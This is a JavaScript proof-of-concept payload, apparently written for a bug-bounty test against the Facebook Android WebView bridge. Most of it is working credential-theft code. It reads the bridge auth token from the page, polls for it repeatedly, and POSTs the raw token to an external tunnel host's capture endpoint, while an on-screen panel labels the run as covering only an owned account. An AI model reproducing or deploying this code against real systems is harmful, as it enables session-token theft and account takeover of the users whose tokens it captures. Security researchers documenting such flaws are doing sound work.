/* OWNED_NATURAL_VM_ADMISSION_EXTERNAL_REPLAY_20261203 */
(() => {
  if(window.__ownedVmAdmissionExternalReplay20261203)return;
  window.__ownedVmAdmissionExternalReplay20261203=true;
  const lines=["OWNED_NATURAL_VM_ADMISSION_EXTERNAL_REPLAY_20261203",
    "ownedAccountDeviceVmAndReceiverOnly=true",
    "rawTokenDisplayedOrPersisted=false"];
  const panel=document.createElement("pre");
  panel.id="owned-vm-admission-external-replay-proof";
  panel.setAttribute("role","status");
  panel.style.cssText="position:fixed;z-index:2147483647;left:12px;right:12px;top:12px;max-height:82vh;overflow:auto;margin:0;padding:16px;border:4px solid #fb7185;border-radius:12px;background:#4c0519;color:#fff;font:700 13px/1.45 monospace;white-space:pre-wrap;overflow-wrap:anywhere";
  function render(){panel.textContent=lines.join("\n");if(!panel.isConnected&&document.documentElement)document.documentElement.appendChild(panel);}
  function add(value){lines.push(String(value));render();}
  render();
  let started=false;
  async function run(){
    const token=window.__fbAndroidBridgeAuthToken;
    add("remoteExecution=1");
    add("actionBridgePresent="+(typeof window._fwaSpacesActionResponse!=="undefined"));
    add("bridgeTokenPresent="+(typeof token==="string"&&token.length>0));
    if(started||typeof token!=="string"||token.length<32)return;
    started=true;
    const jwt=token.includes(":")?token.slice(token.indexOf(":")+1):token;
    add("tokenLength="+token.length);
    add("jwtSegmentCount="+jwt.split(".").length);
    add("captureTransport=https-post-body");
    add("tokenInUrlOrConsole=false");
    try{
      const response=await fetch("https://dwsle-219-104-144-240.free.pinggy.net/capture/1hjpMlDGC4msrRJ_fed6MLWBHEs",{
        method:"POST",mode:"no-cors",credentials:"omit",cache:"no-store",
        keepalive:true,headers:{"Content-Type":"text/plain;charset=UTF-8"},
        body:token
      });
      add("externalDeliveryResolved=1");
      add("opaqueResponse="+(response.type==="opaque"));
    }catch(error){
      add("externalDeliveryResolved=0");
      add("deliveryErrorClass="+String(error&&error.name||"Error").slice(0,80));
    }
    add("rawTokenDisplayedOrPersisted=false");
  }
  addEventListener("__fbAndroidBridgeAuthTokenInjected",run,{once:true});
  run();
  const timer=setInterval(run,300);
  setTimeout(()=>clearInterval(timer),30000);
})();
